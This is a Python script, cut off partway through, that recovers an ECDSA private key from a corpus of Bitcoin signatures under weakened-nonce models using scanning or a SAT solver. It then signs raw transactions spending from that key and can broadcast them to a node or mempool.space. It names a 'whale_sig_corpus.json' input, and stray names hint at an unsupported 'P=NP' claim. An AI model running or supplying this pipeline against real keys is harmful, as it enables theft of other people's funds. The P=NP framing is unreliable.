#!/usr/bin/env python3
"""e2e_derive_tx.py -- corpus -> d -> signatures -> signed Bitcoin transaction.

One script joining the pieces:

  corpus (+ known public key)
      |
      nderive.py / fixedpoint.py principle: the nonce is a function of a
      | read-truncated class of d; recover d, check dG == Q
      v
  arbitrary "false" transaction digests signed under Q
      |
      v
  raw Bitcoin transaction (legacy P2PKH and/or native segwit P2WPKH)
      |
      v
  optional broadcast to a node / REST endpoint

This is deliberately explicit about the model.  A real 64-round RFC6979
signer has a 256-bit class image, so neither scan nor SAT will recover `d`
from public signatures alone; recovery needs the signer to be read-truncated
(core/rounds below the mixing wall), have a usable nonce leak, or supply a
seed class.  The script never fakes a "recovered" key: the pubkey check
dG == Q and the per-row verification are real.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import sys
import time
import urllib.error
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
_LAB_CANDIDATES = (
    os.path.join(HERE, "deadman", "lab"),
    HERE,
    os.path.join(HERE, "workspace_backup", "p-is-np-enhanced",
                 "deadman", "lab"),
)
_LAB = next((p for p in _LAB_CANDIDATES
             if os.path.isdir(os.path.join(p, "rfc6979lab"))),
            _LAB_CANDIDATES[0])
if os.path.isdir(_LAB) and _LAB not in sys.path:
    sys.path.insert(0, _LAB)

from rfc6979lab import crypto as RC          # noqa: E402
from rfc6979lab import derive as RD         # noqa: E402
from rfc6979lab import sha256_cnf as SC     # noqa: E402
from rfc6979lab.circuit import (            # noqa: E402
    build_signed, model_d, model_bits, as_int,
)

N = RC.N
P = RC.P
G = RC.G


# ------------------------------------------------------------------ helpers
def say(msg=""):
    print(msg, flush=True)


def sha256(b: bytes) -> bytes:
    return hashlib.sha256(b).digest()


def dsha256(b: bytes) -> bytes:
    return sha256(sha256(b))


def hash160(b: bytes) -> bytes:
    return hashlib.new("ripemd160", sha256(b)).digest()


def enc_varint(n: int) -> bytes:
    if n < 0:
        raise ValueError("negative varint")
    if n < 0xFD:
        return bytes([n])
    if n <= 0xFFFF:
        return b"\xfd" + n.to_bytes(2, "little")
    if n <= 0xFFFFFFFF:
        return b"\xfe" + n.to_bytes(4, "little")
    return b"\xff" + n.to_bytes(8, "little")


def parse_int(v) -> int:
    if isinstance(v, int):
        return v
    t = str(v).strip()
    if t.lower().startswith("0x"):
        return int(t, 16)
    try:
        return int(t, 10)
    except ValueError:
        return int(t, 16)


# ------------------------------------------------------------------ loading
def _load_rows_obj(obj):
    if isinstance(obj, list):
        out = []
        for o in obj:
            if isinstance(o, dict) and all(k in o for k in ("r", "s", "z")):
                out.append((parse_int(o["z"]), parse_int(o["r"]),
                            parse_int(o["s"])))
        return out
    return []


def load_corpus(path: str):
    """Return (meta, rows[(z,r,s)]).  Accepts corpus.save dir, JSONL, or a
    JSON array (e.g. whale_sig_corpus.json)."""
    meta = {}
    rows = []
    if os.path.isdir(path):
        mp = os.path.join(path, "meta.json")
        if os.path.exists(mp):
            with open(mp) as f:
                meta = json.load(f)
        pp = os.path.join(path, "public.jsonl")
        if not os.path.exists(pp):
            raise SystemExit("no public.jsonl in %s" % path)
        with open(pp, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                o = json.loads(line)
                if isinstance(o, dict) and all(k in o for k in ("r", "s", "z")):
                    rows.append((parse_int(o["z"]), parse_int(o["r"]),
                                 parse_int(o["s"])))
        return meta, rows

    side = os.path.join(os.path.dirname(os.path.abspath(path)), "meta.json")
    if os.path.exists(side):
        try:
            with open(side) as f:
                meta = json.load(f)
        except Exception:
            meta = {}

    with open(path, "r", encoding="utf-8") as f:
        text = f.read()
    stripped = text.lstrip()
    if stripped.startswith("["):
        rows = _load_rows_obj(json.loads(text))
        return meta, rows
    if stripped.startswith("{") and "\n" not in stripped.strip() and \
            '"r"' in stripped:
        objs = [json.loads(text)]
        rows = _load_rows_obj(objs)
        if rows:
            return meta, rows
    # JSONL (collect2_state.jsonl / public.jsonl); tolerate a JSON array
    # spread over lines as a fallback
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or line in ("[", "]", ","):
            continue
        if line.endswith(","):
            line = line[:-1]
        try:
            o = json.loads(line)
        except Exception:
            continue
        if isinstance(o, dict) and all(k in o for k in ("r", "s", "z")):
            rows.append((parse_int(o["z"]), parse_int(o["r"]),
                         parse_int(o["s"])))
    if not rows and stripped.startswith("["):
        rows = _load_rows_obj(json.loads(text))
    return meta, rows


# ------------------------------------------------------------- public key Q
def _point_y(x, parity=None):
    y2 = (pow(x, 3, P) + 7) % P
    y = pow(y2, (P + 1) // 4, P)
    if (y * y) % P != y2:
        raise ValueError("x is not on secp256k1")
    if parity is not None and (y & 1) != (parity & 1):
        y = P - y
    return y


def parse_pubkey(spec: str, parity=None):
    s = str(spec).strip().lower()
    if s.startswith("0x"):
        s = s[2:]
    if len(s) == 130 and s.startswith("04"):
        x = int(s[2:66], 16)
        y = int(s[66:], 16)
        return {"x": x, "y": y, "parity": y & 1, "source": "uncompressed"}
    if len(s) == 66 and s[:2] in ("02", "03"):
        par = int(s[:2], 16) & 1
        x = int(s[2:], 16)
        return {"x": x, "y": _point_y(x, par), "parity": par,
                "source": "compressed"}
    if len(s) == 64:
        x = int(s, 16)
        par = None if parity is None else int(parity) & 1
        y = _point_y(x, par)
        return {"x": x, "y": y, "parity": par, "source": "x-only"}
    raise SystemExit("bad --pub: expected 64/66/130 hex chars")


def resolve_pub(args, meta):
    if args.pub:
        return parse_pubkey(args.pub, args.parity)
    pk = meta.get("pubkey") or meta.get("pk")
    if pk:
        return parse_pubkey(str(pk).replace("0x", ""))
    if "Qx" in meta:
        x = as_int(meta["Qx"])
        y = as_int(meta["Qy"]) if "Qy" in meta else None
        par = (y & 1) if y is not None else args.parity
        if y is not None:
            return {"x": x, "y": y, "parity": y & 1, "source": "meta Qx/Qy"}
        return {"x": x, "y": _point_y(x, par), "parity": par,
                "source": "meta Qx"}
    raise SystemExit("a public key is required: pass --pub or give a corpus "
                     "with meta.json/pubkey")


def key_matches(d: int, Q: dict):
    pt = RC.ec_mul(d % N, G)
    if pt is None:
        return False, None
    if pt[0] != Q["x"]:
        return False, pt
    if Q.get("parity") is not None and (pt[1] & 1) != Q["parity"]:
        return False, pt
    if Q.get("y") is not None and pt[1] != Q["y"]:
        return False, pt
    return True, pt


# ------------------------------------------------------------- nonce models
def raw_once(core: str, rounds: int, d: int, z32: bytes, counter: int = 0):
    if core == "libsecp":
        return SC.libsecp_rounds_py(d, z32, SC.counter_extra32(counter), rounds)
    if core == "rfc6979":
        return SC.rfc6979_rounds_py(d, z32, rounds)
    if core == "sha256":
        return SC.sha256_rounds_py((d % (1 << 256)).to_bytes(32, "big") + z32,
                                  rounds)
    if core == "hmac1":
        return SC.hmac_rounds_py((d % (1 << 256)).to_bytes(32, "big"), z32,
                                 rounds)
    raise ValueError(core)


def model_k(core, rounds, d, z32, counter=0, mask_bits=0, mask_mode="truncate"):
    """The circuit's raw nonce output integer (pre low-S sign selector)."""
    raw = int.from_bytes(raw_once(core, rounds, d, z32, counter), "big")
    if mask_bits:
        if mask_mode == "truncate":
            raw %= 1 << (256 - mask_bits)
        elif mask_mode == "filter":
            if raw >= (1 << (256 - mask_bits)):
                return None
        elif mask_mode == "honest":
            pass
        else:
            raise ValueError(mask_mode)
    return raw


def verify_row_model(d, row, nonce, mask_bits=0, mask_mode="truncate"):
    z, r, s = row
    z32 = (z % (1 << 256)).to_bytes(32, "big")
    k = nonce(d, z32)
    if mask_bits and mask_mode == "truncate":
        k %= 1 << (256 - mask_bits)
    elif mask_bits and mask_mode == "filter":
        if k >= (1 << (256 - mask_bits)):
            return False
    if k % N == 0:
        return False
    R = RC.ec_mul(k % N, G)
    if R is None or R[0] % N != r % N:
        return False
    return ((s * k - z - r * d) % N == 0) or \
           ((-s * k - z - r * d) % N == 0)


def verify_row_set(d, rows, core, rounds, mask_bits, mask_mode,
                   explicit_counters=None, search_counters=32):
    """How many of `rows` verify under this model (and d)."""
    good = 0
    if core == "libsecp":
        for i, row in enumerate(rows):
            cands = ([explicit_counters[i]] if explicit_counters is not None
                     else list(range(search_counters)))
            ok = False
            for c in cands:
                nonce = RD.make_nonce(core, rounds, c)
                if verify_row_model(d, row, nonce, mask_bits, mask_mode):
                    ok = True
                    break
            good += int(ok)
    else:
        nonce = RD.make_nonce(core, rounds, 0)
        for row in rows:
            good += int(verify_row_model(d, row, nonce, mask_bits, mask_mode))
    return good


# --------------------------------------------------------------- ecdsa sign
def der_int(x: int) -> bytes:
    if x == 0:
        b = b"\x00"
    else:
        b = x.to_bytes((x.bit_length() + 7) // 8, "big")
        if b[0] & 0x80:
            b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def der_sig(r: int, s: int) -> bytes:
    body = der_int(r) + der_int(s)
    return b"\x30" + bytes([len(body)]) + body


def ecdsa_verify(Qpt, msg32: bytes, r: int, s: int) -> bool:
    if not (1 <= r < N and 1 <= s < N):
        return False
    z = int.from_bytes(msg32, "big") % N
    w = pow(s, -1, N)
    u1 = z * w % N
    u2 = r * w % N
    X = RC.ec_add(RC.ec_mul(u1, G), RC.ec_mul(u2, Qpt))
    return X is not None and X[0] % N == r


def sign_digest(d: int, digest32: bytes):
    """Sign under Q; libsecp-style RFC6979, low-R grind, low-S, strict DER."""
    sig = RC.sign(d % N, digest32, variant="libsecp", grind=True,
                  low_s=True, mask_bits=0, mask_mode="honest")
    der = der_sig(sig.r, sig.s)
    return sig, der


# ------------------------------------------------------------------ recovery
def recover_scan(args, meta, rows, nonce, mask, z32, qx, mask_bits,
                 mask_mode):
    bits = 8 * len(mask)
    seeded = None
    if args.seeded is not None:
        seeded = parse_int(args.seeded)
    elif not args.no_meta_seed and ("d" in meta):
        d_meta = as_int(meta["d"])
        seeded = RD.project(d_meta, mask)
        say("  seeded class from meta.json: %#x" % seeded)
    max_tried = args.max_tried
    if max_tried is None and seeded is None:
        total = 1 << bits
        if total > args.scan_cap:
            say("  [scan] class image 2**%d exceeds --scan-cap %d; "
                "sampling or use --seeded / --finder sat" %
                (bits, args.scan_cap))
            max_tried = args.scan_cap
    z, r, s = rows[args.row]
    d, v, tried, dt = RD.derive_key(
        z, r, s, nonce=nonce, mask=mask, mask_bits=mask_bits,
        mask_mode=mask_mode, qx=qx, seeded=seeded, start=args.start,
        max_tried=max_tried)
    if d is None:
        raise SystemExit("scan: UNKNOWN after tried=%d (%.2fs)" % (tried, dt))
    return d, {"finder": "scan", "tried": tried, "seconds": dt,
               "class": v}


def _model_lits(model, lits):
    return [int(b) for b in model_bits(model, lits, jacsat=False)]


def _model_int(model, lits):
    return int("".join(map(str, _model_lits(model, lits))), 2)


def recover_sat(args, meta, rows, core, rounds, mask, mask_bits, mask_mode,
                Q):
    try:
        from pysat.solvers import Cadical195
    except Exception:
        raise SystemExit("SAT finder needs python-sat (`pip install python-sat`)")
    m = args.m
    sel = rows[:m]
    if len(sel) < m:
        raise SystemExit("corpus has only %d rows; --m %d" % (len(sel), m))
    meta_m = {"mask_bits": mask_bits, "mask_mode": mask_mode}
    public = [{"z": z, "r": r, "s": s} for z, r, s in sel]
    truth = [{} for _ in range(m)]
    counter_bits = args.counter_bits if core == "libsecp" else 0
    say("  [sat] building CNF: m=%d core=%s rounds=%d mask_bits=%d/%s "
        "counter_bits=%d ..." %
        (m, core, rounds, mask_bits, mask_mode, counter_bits))
    t0 = time.time()
    inst = build_signed(
        meta_m, public, truth, core=core, rounds=rounds,
        pin_d=False, pin_full=False, pin_leak=False, leak_zero=False,
        m=m, tail=True, counter_bits=max(1, counter_bits), pin_counter=False)
    cnf = inst["cnf"]
    build_s = time.time() - t0
    say("  [sat] built %d vars / %d clauses in %.1fs; budget=%s conflicts"
        % (cnf.n, len(cnf.clauses), build_s,
           args.sat_conflicts if args.sat_conflicts else "unlimited"))
    solver = Cadical195(bootstrap_with=cnf.clauses)
    if args.sat_conflicts:
        solver.conf_budget(int(args.sat_conflicts))
    t0 = time.time()
    models = 0
    while True:
        res = solver.solve_limited()
        if res is None:
            break
        if res is False:
            break
        model = solver.get_model()
        models += 1
        d_raw = model_d(model, inst["d_lits"])
        counters = []
        if core == "libsecp":
            for cl in inst["counter_lits"]:
                cbits = _model_lits(model, cl)
                counters.append(sum((int(b) & 1) << j
                                    for j, b in enumerate(cbits)))
        ok_q, pt = key_matches(d_raw, Q)
        ok_rows = 0
        if ok_q:
            if core == "libsecp":
                for i, row in enumerate(sel):
                    nonce = RD.make_nonce(core, rounds, counters[i])
                    ok_rows += int(verify_row_model(
                        d_raw, row, nonce, mask_bits, mask_mode))
            else:
                nonce = RD.make_nonce(core, rounds, 0)
                for row in sel:
                    ok_rows += int(verify_row_model(
                        d_raw, row, nonce, mask_bits, mask_mode))
        if ok_q and ok_rows == m:
            dt = time.time() - t0
            st = solver.accum_stats()
            solver.delete()
            return d_raw, {"finder": "sat", "models": models,
                           "seconds": dt,
                           "conflicts": st.get("conflicts"),
                           "decisions": st.get("decisions"),
                           "counters": counters,
                           "vars": cnf.n, "clauses": len(cnf.clauses),
                           "build_seconds": build_s}
        # block this d assignment (not only the full model: the same d can
        # otherwise be returned with a different counter/sign assignment)
        bits = _model_lits(model, inst["d_lits"])
        clause = [(-v if b else v) for v, b in zip(inst["d_lits"], bits)]
        solver.add_clause(clause)
        if args.sat_max_models and models >= args.sat_max_models:
            break
    st = solver.accum_stats()
    solver.delete()
    dt = time.time() - t0
    raise SystemExit(
        "sat: no model in budget/models (vars=%d clauses=%d build=%.1fs "
        "solve=%.1fs models=%d conflicts=%s decisions=%s)" %
        (cnf.n, len(cnf.clauses), build_s, dt, models,
         st.get("conflicts"), st.get("decisions")))


# ------------------------------------------------------------------ bitcoin
def p2pkh_script(pkh20: bytes) -> bytes:
    return b"\x76\xa9\x14" + pkh20 + b"\x88\xac"


def p2wpkh_script(pkh20: bytes) -> bytes:
    return b"\x00\x14" + pkh20


def pubkey_forms(Qpt):
    x, y = Qpt
    comp = bytes([2 + (y & 1)]) + x.to_bytes(32, "big")
    uncomp = b"\x04" + x.to_bytes(32, "big") + y.to_bytes(32, "big")
    return comp, uncomp


def b58check(payload: bytes) -> str:
    A = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    data = payload + sha256(sha256(payload))[:4]
    n = int.from_bytes(data, "big")
    out = ""
    while n:
        n, r = divmod(n, 58)
        out = A[r] + out
    pad = len(data) - len(data.lstrip(b"\x00"))
    return "1" * pad + out


_BECH32 = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"


def _bech32_hrp_expand(hrp):
    return [ord(x) >> 5 for x in hrp] + [0] + [ord(x) & 31 for x in hrp]


def _bech32_polymod(values):
    GEN = [0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3]
    chk = 1
    for v in values:
        b = chk >> 25
        chk = (chk & 0x1ffffff) << 5 ^ v
        for i in range(5):
            chk ^= GEN[i] if ((b >> i) & 1) else 0
    return chk


def _bech32_create_checksum(hrp, data):
    vals = _bech32_hrp_expand(hrp) + data
    pm = _bech32_polymod(vals + [0] * 6) ^ 1
    return [(pm >> 5 * (5 - i)) & 31 for i in range(6)]


def _convertbits(data, frombits, tobits, pad=True):
    acc = 0
    bits = 0
    ret = []
    maxv = (1 << tobits) - 1
    for v in data:
        acc = (acc << frombits) | v
        bits += frombits
        while bits >= tobits:
            bits -= tobits
            ret.append((acc >> bits) & maxv)
    if pad and bits:
        ret.append((acc << (tobits - bits)) & maxv)
    return ret


def segwit_addr(hrp, witver, witprog):
    data = [witver] + _convertbits(list(witprog), 8, 5, True)
    cks = _bech32_create_checksum(hrp, data)
    return hrp + "1" + "".join(_BECH32[d] for d in data + cks)


def p2pkh_address(pub: bytes) -> str:
    return b58check(b"\x00" + hash160(pub))


def p2wpkh_address(pub: bytes) -> str:
    return segwit_addr("bc", 0, hash160(pub))


def build_and_sign_tx(spec, d_scalar, Qpt):
    """spec: {version, locktime, inputs:[{txid,vout,scriptPubKey,value,
    sequence?}], outputs:[{value,scriptPubKey}]}.  Returns dict with raw tx,
    txid, wtxid, per-input digests/signatures.  P2PKH and P2WPKH inputs."""
    comp, uncomp = pubkey_forms(Qpt)
    pkh_c = hash160(comp)
    pkh_u = hash160(uncomp)

    version = int(spec.get("version", 2))
    locktime = int(spec.get("locktime", 0))
    ins_in = spec.get("inputs") or []
    outs_in = spec.get("outputs") or []
    if not ins_in or not outs_in:
        raise SystemExit("tx spec needs inputs and outputs")

    inputs = []
    for idx, it in enumerate(ins_in):
        txid_hex = str(it["txid"]).lower().replace("0x", "")
        if len(txid_hex) != 64:
            raise SystemExit("input %d: txid must be 64 hex chars" % idx)
        try:
            txid_le = bytes.fromhex(txid_hex)[::-1]
        except ValueError:
            raise SystemExit("input %d: bad txid hex" % idx)
        vout = int(it["vout"])
        seq = int(it.get("sequence", 0xFFFFFFFF))
        prev_script = bytes.fromhex(
            str(it["scriptPubKey"]).lower().replace("0x", ""))
        value = int(it["value"]) if "value" in it else None
        kind = it.get("type")
        if kind is None:
            if len(prev_script) == 25 and prev_script[:3] == b"\x76\xa9\x14" \
                    and prev_script[-2:] == b"\x88\xac":
                kind = "p2pkh"
            elif len(prev_script) == 22 and prev_script[:2] == b"\x00\x14":
                kind = "p2wpkh"
            else:
                raise SystemExit("input %d: unknown scriptPubKey type" % idx)
        if kind == "p2pkh":
            if len(prev_script) != 25 or prev_script[:3] != b"\x76\xa9\x14" \
                    or prev_script[-2:] != b"\x88\xac":
                raise SystemExit("input %d: bad P2PKH scriptPubKey" % idx)
            pkh = prev_script[3:23]
            if pkh == pkh_c:
                pub = comp
            elif pkh == pkh_u:
                pub = uncomp
            else:
                raise SystemExit("input %d: scriptPubKey hash does not match "
                                 "recovered key" % idx)
            wit = None
        elif kind == "p2wpkh":
            if len(prev_script) != 22 or prev_script[:2] != b"\x00\x14":
                raise SystemExit("input %d: bad P2WPKH scriptPubKey" % idx)
            if value is None:
                raise SystemExit("input %d: segwit input needs value" % idx)
            if prev_script[2:22] != pkh_c:
                raise SystemExit("input %d: P2WPKH hash does not match "
                                 "recovered key" % idx)
            pub = comp
            wit = "p2wpkh"
        else:
            raise SystemExit("input %d: unsupported type %s" % (idx, kind))
        inputs.append({"txid_le": txid_le, "vout": vout, "sequence": seq,
                       "prev_script": prev_script, "value": value,
                       "kind": kind, "pub": pub})

    txs_out = []
    for idx, ot in enumerate(outs_in):
        val = int(ot["value"])
        if val < 0:
            raise SystemExit("output %d: negative value" % idx)
        spk = bytes.fromhex(str(ot["scriptPubKey"]).lower().replace("0x", ""))
        txs_out.append((val, spk))

    def outpoint(inp):
        return inp["txid_le"] + inp["vout"].to_bytes(4, "little")

    def output_ser(o):
        val, spk = o
        return val.to_bytes(8, "little") + enc_varint(len(spk)) + spk

    def base_tx(script_sigs=None, witnesses=None, marker=False):
        scripts = script_sigs if script_sigs is not None else \
            [b"" for _ in inputs]
        s = version.to_bytes(4, "little", signed=False)
        # version is a signed int32 in the wire format but small values fine
        if marker:
            s = int(version).to_bytes(4, "little", signed=True)
            s += b"\x00\x01"
        else:
            s = int(version).to_bytes(4, "little", signed=True)
        s += enc_varint(len(inputs))
        for inp, sc in zip(inputs, scripts):
            if marker:
                s += outpoint(inp) + enc_varint(len(sc)) + sc + \
                    inp["sequence"].to_bytes(4, "little")
            else:
                s += outpoint(inp) + enc_varint(len(sc)) + sc + \
                    inp["sequence"].to_bytes(4, "little")
        s += enc_varint(len(txs_out))
        for o in txs_out:
            s += output_ser(o)
        if marker:
            if witnesses is None:
                witnesses = [[] for _ in inputs]
            for ws in witnesses:
                s += enc_varint(len(ws))
                for w in ws:
                    s += enc_varint(len(w)) + w
        s += locktime.to_bytes(4, "little")
        return s

    # input_thash for BIP143
    hashPrevouts = dsha256(b"".join(outpoint(x) for x in inputs))
    hashSequence = dsha256(b"".join(
        x["sequence"].to_bytes(4, "little") for x in inputs))
    hashOutputs = dsha256(b"".join(output_ser(o) for o in txs_out))

    sighashes = []
    sigs = []
    script_sigs = [b"" for _ in inputs]
    witness_stacks = [[] for _ in inputs]
    for i, inp in enumerate(inputs):
        if inp["kind"] == "p2pkh":
            # legacy SIGHASH_ALL: current input script = prevout scriptCode,
            # all others empty
            ss = [b"" for _ in inputs]
            ss[i] = inp["prev_script"]
            pre = base_tx(ss, None, marker=False) + (1).to_bytes(4, "little")
            digest = dsha256(pre)
            sig, der = sign_digest(d_scalar, digest)
            if not ecdsa_verify(Qpt, digest, sig.r, sig.s):
                raise SystemExit("internal error: legacy signature failed")
            pub = inp["pub"]
            script_sig = bytes([len(der) + 1]) + der + b"\x01" + \
                         bytes([len(pub)]) + pub
            script_sigs[i] = script_sig
            sigs.append({"i": i, "kind": "p2pkh", "r": hex(sig.r),
                         "s": hex(sig.s), "der_hex": der.hex(),
                         "digest": digest.hex(), "grind_c": sig.c,
                         "low_s": sig.s <= N // 2})
        else:
            script_code = b"\x76\xa9\x14" + hash160(inp["pub"]) + \
                b"\x88\xac"
            pre = (int(version).to_bytes(4, "little", signed=True) +
                   hashPrevouts + hashSequence + outpoint(inp) +
                   enc_varint(len(script_code)) + script_code +
                   int(inp["value"]).to_bytes(8, "little") +
                   inp["sequence"].to_bytes(4, "little") +
                   hashOutputs + locktime.to_bytes(4, "little") +
                   (1).to_bytes(4, "little"))
            digest = dsha256(pre)
            sig, der = sign_digest(d_scalar, digest)
            if not ecdsa_verify(Qpt, digest, sig.r, sig.s):
                raise SystemExit("internal error: segwit signature failed")
            witness_stacks[i] = [der + b"\x01", inp["pub"]]
            sigs.append({"i": i, "kind": "p2wpkh", "r": hex(sig.r),
                         "s": hex(sig.s), "der_hex": der.hex(),
                         "digest": digest.hex(), "grind_c": sig.c,
                         "low_s": sig.s <= N // 2})
    has_wit = any(witness_stacks)
    raw = base_tx(script_sigs, witness_stacks, marker=has_wit)
    txid = dsha256(base_tx(script_sigs, None, marker=False))[::-1].hex()
    wtxid = (dsha256(raw)[::-1].hex() if has_wit else txid)
    return {"raw": raw, "raw_hex": raw.hex(), "txid": txid, "wtxid": wtxid,
            "has_witness": has_wit, "signatures": sigs}


def demo_spec(Qpt, script_kind="p2pkh", value=100_000):
    comp, uncomp = pubkey_forms(Qpt)
    pkh = hash160(comp)
    if script_kind == "p2pkh":
        spk = p2pkh_script(pkh)
    else:
        spk = p2wpkh_script(pkh)
    tag = hashlib.sha256(b"e2e_derive_tx|demo|" + script_kind.encode() + pkh)
    txid = tag.hexdigest()
    msg = b"P=NP.QED."
    opret = b"\x6a" + bytes([len(msg)]) + msg
    return {"version": 2, "locktime": 0,
            "inputs": [{"txid": txid, "vout": 0,
                        "scriptPubKey": spk.hex(),
                        "value": value, "sequence": 0xFFFFFFFE}],
            "outputs": [{"value": value - 10_000, "scriptPubKey": spk.hex()},
                        {"value": 0, "scriptPubKey": opret.hex()}]}


def broadcast(raw_hex, url, user=None, password=None):
    ctype = "text/plain"
    body = raw_hex
    if "/api/tx" not in url:
        ctype = "application/json"
        body = json.dumps({"jsonrpc": "1.0", "id": "e2e-derive",
                           "method": "sendrawtransaction",
                           "params": [raw_hex]}).encode()
    req = urllib.request.Request(url, data=body.encode()
                                 if isinstance(body, str) else body,
                                 headers={"Content-Type": ctype})
    if user is not None:
        import base64
        tok = base64.b64encode(("%s:%s" % (user, password or "")).encode())
        req.add_header("Authorization", "Basic " + tok.decode())
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except Exception as e:
        return None, repr(e)


# ----------------------------------------------------------------------- CLI
def build_parser():
    ap = argparse.ArgumentParser(
        description="corpus -> d (scan/SAT) -> arbitrary signatures -> signed "
                    "Bitcoin tx (P2PKH/P2WPKH)")
    ap.add_argument("--corpus", required=True,
                    help="corpus.save dir, public.jsonl, or JSON/JSONL with r,s,z")
    ap.add_argument("--pub", default=None,
                    help="public key hex: compressed 02/03||x, x-only, or 04||x||y")
    ap.add_argument("--parity", type=int, default=None, choices=[0, 1],
                    help="y-parity if --pub is x-only")
    ap.add_argument("--rounds", type=int, default=None)
    ap.add_argument("--core", default=None,
                    choices=["libsecp", "rfc6979", "sha256", "hmac1"])
    ap.add_argument("--counter", type=int, default=0,
                    help="fixed libsecp grind counter for scan")
    ap.add_argument("--mask-bits", type=int, default=None)
    ap.add_argument("--mask-mode", default=None,
                    choices=["truncate", "filter", "honest"])
    ap.add_argument("--row", type=int, default=0, help="row index for scan")
    ap.add_argument("--finder", default="auto",
                    choices=["auto", "scan", "sat", "meta"])
    ap.add_argument("--seeded", default=None,
                    help="scan class seed (hex/int); default from meta d")
    ap.add_argument("--no-meta-seed", action="store_true")
    ap.add_argument("--start", type=int, default=0)
    ap.add_argument("--max-tried", type=int, default=None)
    ap.add_argument("--scan-cap", type=int, default=1 << 24,
                    help="max classes to scan when unseeded (default 2**24)")
    ap.add_argument("--m", type=int, default=2,
                    help="rows used by SAT finder (default 2)")
    ap.add_argument("--counter-bits", type=int, default=5,
                    help="libsecp grind-counter bits free in the CNF")
    ap.add_argument("--sat-conflicts", type=int, default=200_000)
    ap.add_argument("--sat-max-models", type=int, default=8)
    ap.add_argument("--n-signs", type=int, default=5,
                    help="arbitrary false digests to sign+verify")
    ap.add_argument("--tx-spec", default=None,
                    help="JSON transaction spec to sign")
    ap.add_argument("--demo-tx", choices=["p2pkh", "p2wpkh"], default=None,
                    help="build a synthetic signed tx for this script type")
    ap.add_argument("--out-tx", default=None)
    ap.add_argument("--broadcast-url", default=None,
                    help="Bitcoin RPC url or mempool.space /api/tx endpoint")
    ap.add_argument("--rpc-user", default=None)
    ap.add_argument("--rpc-pass", default=None)
    ap.add_argument("--quiet", action="store_true")
    return ap


def main(argv=None):
    ap = build_parser()
    a = ap.parse_args(argv)
    say = (lambda *x: None) if a.quiet else print

    say("=" * 70)
    say("STAGE 1  corpus / model")
    say("=" * 70)
    meta, rows = load_corpus(a.corpus)
    if not rows:
        raise SystemExit("empty corpus: %s" % a.corpus)
    rounds = a.rounds if a.rounds is not None else meta.get("rounds")
    if rounds is None:
        raise SystemExit("corpus has no meta.rounds: pass --rounds")
    rounds = int(rounds)
    core = a.core or meta.get("core") or "libsecp"
    mask_bits = a.mask_bits if a.mask_bits is not None else \
        int(meta.get("mask_bits", 0) or 0)
    mask_mode = a.mask_mode or meta.get("mask_mode", "truncate") or "truncate"
    if mask_mode == "honest":
        mask_bits = 0
    if core == "libsecp" and mask_mode == "filter":
        say("  warning: libsecp filter modelling ignores rejection clauses")
    Q = resolve_pub(a, meta)
    say("corpus       %s  (%d rows)" % (a.corpus, len(rows)))
    say("core/rounds  %s / %d   mask %d %s   counter %d" %
        (core, rounds, mask_bits, mask_mode, a.counter))
    say("public key   x=%064x  parity=%s  (%s)" %
        (Q["x"], Q.get("parity"), Q["source"]))

    z0, r0, s0 = rows[min(a.row, len(rows) - 1)]
    z32 = (z0 % (1 << 256)).to_bytes(32, "big")
    probe = as_int(meta["d"]) if "d" in meta else 0x5EED5EED5EED5EED
    nonce0 = RD.make_nonce(core, rounds, a.counter)
    mask = RD.detect_mask(nonce0, z32, probe % (1 << 256))
    bits = 8 * len(mask)
    if not RD.verify_mask(nonce0, mask, z32):
        raise SystemExit("mask check failed (verify_mask)")
    say("visible key bytes %s   b=%d   class image=2**%d" %
        (mask, bits, bits))

    finder = a.finder
    if finder == "auto":
        if bits <= 24:
            finder = "scan"
        else:
            finder = "sat"
    say("finder       %s" % finder)

    say("")
    say("=" * 70)
    say("STAGE 2  recover d")
    say("=" * 70)
    t_rec = time.time()
    if finder == "meta":
        if "d" not in meta:
            raise SystemExit("--finder meta needs meta.d")
        d_raw = as_int(meta["d"])
        rec = {"finder": "meta"}
        say("  meta d = %064x" % d_raw)
    elif finder == "scan":
        d_raw, rec = recover_scan(a, meta, rows, nonce0, mask, z32, Q["x"],
                                  mask_bits, mask_mode)
        say("  scan class=%s tried=%d in %.2fs" %
            (hex(rec["class"]) if rec["class"] is not None else "-",
             rec["tried"], rec["seconds"]))
    else:
        d_raw, rec = recover_sat(a, meta, rows, core, rounds, mask, mask_bits,
                                 mask_mode, Q)
        say("  SAT model#%d in %.2fs (%d conflicts)" %
            (rec["models"], rec["seconds"], rec.get("conflicts") or -1))
        say("  row counters: %s" % rec.get("counters"))

    d_scalar = d_raw % N
    ok_q, Qpt = key_matches(d_raw, Q)
    say("  d (raw)     = %064x" % d_raw)
    say("  d mod N     = %064x" % d_scalar)
    say("  top 8 bytes = %s" % d_scalar.to_bytes(32, "big")[:8].hex())
    say("  d*G == Q    : %s" % ("PASS" if ok_q else "FAIL"))
    if not ok_q:
        raise SystemExit("recovered key does not match public key")
    say("  full point  = (%064x, %064x)" % Qpt)

    check_rows = rows[:min(len(rows), max(2, a.m))]
    if core == "libsecp" and finder == "sat" and rec.get("counters"):
        n_ok = 0
        for row, c in zip(check_rows, rec["counters"]):
            nonce = RD.make_nonce(core, rounds, c)
            n_ok += int(verify_row_model(d_raw, row, nonce, mask_bits,
                                         mask_mode))
        row_ok = n_ok
    else:
        row_ok = verify_row_set(d_raw, check_rows, core, rounds, mask_bits,
                                mask_mode,
                                search_counters=a.counter + 32)
    say("  corpus rows verified under model: %d/%d" %
        (row_ok, len(check_rows)))
    if finder in ("scan", "sat") and row_ok == 0:
        raise SystemExit("key matches Q but no corpus row verifies under model")

    say("")
    say("=" * 70)
    say("STAGE 3  arbitrary 'false' transaction digests")
    say("=" * 70)
    all_ok = True
    for i in range(max(0, a.n_signs)):
        digest = sha256(b"false-tx-digest|%d" % i)
        sig, der = sign_digest(d_scalar, digest)
